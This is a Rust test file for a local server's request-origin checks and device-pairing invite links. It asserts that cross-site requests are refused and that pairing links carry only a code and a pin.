fn a_local_request_is_still_local_and_a_same_origin_page_is_still_allowed_and_another_sites_page_still_refused() {
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        // Local: this machine, its own name, the host's token, no origin.
        let hello: Value = read_body_json(call_service(&app, local(get("/v1/hello")).to_request()).await).await;
        assert_eq!(hello["local"], true);
        let called = call_service(&app, local(post("/v1/call", json!({ "tool": "list_components" }))).to_request()).await;
        assert_eq!(called.status(), 200);
        // By the name the home network knows it by it is this server, but
        // not this machine to itself: a device's routes, never a local one's.
        let by_name = local(post("/v1/call", json!({ "tool": "list_components" }))).insert_header(("host", "studio.local:8443"));
        assert_eq!(said(call_service(&app, by_name.to_request()).await).await.1, Some(Code::NotPaired));
        let hello: Value = read_body_json(call_service(&app, local(get("/v1/hello")).insert_header(("host", "studio.local:8443")).to_request()).await).await;
        assert_eq!(hello.get("local"), None);

        // A page this server itself served, by any of its names: allowed,
        // as a device, with the token the page was paired with.
        for own in ["studio.local:8443", "127.0.0.1:8443", "localhost:8443"] {
            let page = with(ORDINARY, get("/v1/instances")).insert_header(("host", own)).insert_header(("origin", format!("https://{own}")));
            assert_eq!(call_service(&app, page.to_request()).await.status(), 200, "{own}");
        }
        // The same page, when its request names the host in its first line.
        let in_the_line = with(ORDINARY, get("https://studio.local:8443/v1/instances")).insert_header(("origin", "https://studio.local:8443"));
        assert_eq!(call_service(&app, in_the_line.to_request()).await.status(), 200);
        // Even its own page is never local, whatever it carries.
        let own_page = local(post("/v1/call", json!({ "tool": "list_components" }))).insert_header(("origin", "https://127.0.0.1:8443"));
        assert_eq!(said(call_service(&app, own_page.to_request()).await).await.1, Some(Code::OriginRefused));

        // A page of another site that reaches the server by its own name:
        // past the host check, and refused by the `Origin` rule.
        let other_site = with(ORDINARY, get("/v1/instances")).insert_header(("host", "studio.local:8443")).insert_header(("origin", "https://evil.example"));
        assert_eq!(said(call_service(&app, other_site.to_request()).await).await.1, Some(Code::OriginRefused));
        // One of our names as the origin, another of our names as the host: two sites.
        let mixed = with(ORDINARY, get("/v1/instances")).insert_header(("host", "studio.local:8443")).insert_header(("origin", "https://127.0.0.1:8443"));
        assert_eq!(said(call_service(&app, mixed.to_request()).await).await.1, Some(Code::OriginRefused));
    });
}

#[test]
fn the_link_names_the_mac_by_its_local_name_when_it_has_one_and_by_its_address_otherwise() {
    let server = server(true);
    let now = now();
    // Opened to be shown by name, on a Mac that has one.
    let code = server.open_as(Some(Grant::Watch));
    let invite = server.shared.invite(now).unwrap();
    assert_eq!((invite.address.as_str(), invite.port, invite.code.as_str()), ("studio.local", 8443, code.as_str()));
    assert_eq!(invite.link(), format!("https://studio.local:8443/#pair={code}&pin={}", invite.pin.to_link()));
    assert_eq!(dry_core::remote::Invite::read(&invite.link()), Ok(invite));
    // The address form of the same Mac: asked for when the code is opened.
    let code = server.shared.door().open_as(now, [9, 9, 9, 9, 9, 9], Some(Grant::Watch), false);
    assert_eq!(server.shared.invite(now).unwrap().link(), format!("https://192.168.1.20:8443/#pair={code}&pin=BwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwcHBwc"));
    // An ordinary code is shown by the address, as it always was.
    server.shared.door().open(now, [8; 6]);
    assert_eq!(server.shared.invite(now).unwrap().address, "192.168.1.20");

    // A Mac with no name: by its address, whatever was asked.
    let nameless = Shared::new("Studio Mac", server.still.clone(), server.devices.clone(), server.owner.clone()).shown_at("192.168.1.20", dry_core::remote::Pin([7; 32]));
    nameless.listens_on(8443);
    nameless.door().open_as(now, [1; 6], Some(Grant::Control), true);
    assert_eq!(nameless.invite(now).unwrap().address, "192.168.1.20");
}

#[test]
fn the_part_of_the_link_after_the_hash_holds_the_code_and_the_pin_and_nothing_else() {
    let server = server(true);
    let code = server.open_as(Some(Grant::Control));
    let link = server.shared.invite(now()).unwrap().link();
    let (before, after) = link.split_once('#').unwrap();
    // What a browser sends to a server, and a server could log: no code, no pin.
    assert_eq!(before, "https://studio.local:8443/");
    let parts: Vec<(&str, &str)> = after.split('&').map(|part| part.split_once('=').unwrap()).collect();
    assert_eq!(parts.iter().map(|(name, _)| *name).collect::<Vec<_>>(), ["pair", "pin"]);
    assert_eq!((parts[0].1, parts[1].1.len()), (code.as_str(), 43));
    // Not the grant: what the code gives is kept on the Mac, and a link
    // cannot be edited into a wider one.
    for word in ["grant", "control", "watch", "remote", "token"] {
        assert!(!link.contains(word), "{word} is in the link: {link}");
    }
}

#[test]
fn a_local_program_reads_what_the_open_code_carries_and_the_remote_device_with_its_grant() {
    let server = server(true);
    rt::System::new().block_on(async {
        let app = init_service(app(server.shared.clone())).await;
        let code = server.open_as(Some(Grant::Watch));
        let open: Value = read_body_json(call_service(&app, local(get("/v1/pairing")).to_request()).await).await;
        assert_eq!((open["grant"].as_str(), open["address"].as_str()), (Some("watch"), Some("studio.local:8443")));
        assert!(open["until"].as_u64().unwrap() > now() + 290 && open["until"].as_u64().unwrap() <= now() + 300);
        pair!(app, &code, "phone");
        let listed: Value = read_body_json(call_service(&app, local(get("/v1/devices")).to_request()).await).await;
        assert_eq!(listed["devices"][0], json!({ "id": "d1", "name": "tablet", "paired": 1, "seen": 1 }), "an ordinary device is listed as it always was");
        assert_eq!((listed["devices"][1]["remote"].as_bool(), listed["devices"][1]["grant"].as_str(), listed["devices"][1]["name"].as_str()), (Some(true), Some("watch"), Some("phone")));
        assert!(!listed.to_string().contains("hash"), "nothing of a token is told");
    });
}

/// A phone pairs through the proxy in front, whose certificate its browser knows; another dry checks the pin of this
/// server's own key, so the link asked for by address leads here.
#[test]
fn a_link_leads_to_the_proxy_in_front_unless_the_address_was_asked_for() {
    let server = server(true);
    let shared = Shared::new("Studio Mac", server.still.clone(), server.devices.clone(), server.owner.clone()).shown_at("192.168.1.20", dry_core::remote::Pin([7; 32])).behind(Some("den.example.ts.net".into()));
    shared.listens_on(8443);
    for (grant, by_name, leads_to) in [(None, false, ("den.example.ts.net", 443)), (Some(Grant::Control), true, ("den.example.ts.net", 443)), (Some(Grant::Control), false, ("192.168.1.20", 8443))] {
        shared.door().open_as(100, [1; 6], grant, by_name);
        let invite = shared.invite(100).unwrap();
        assert_eq!((invite.address.as_str(), invite.port), leads_to);
    }
}
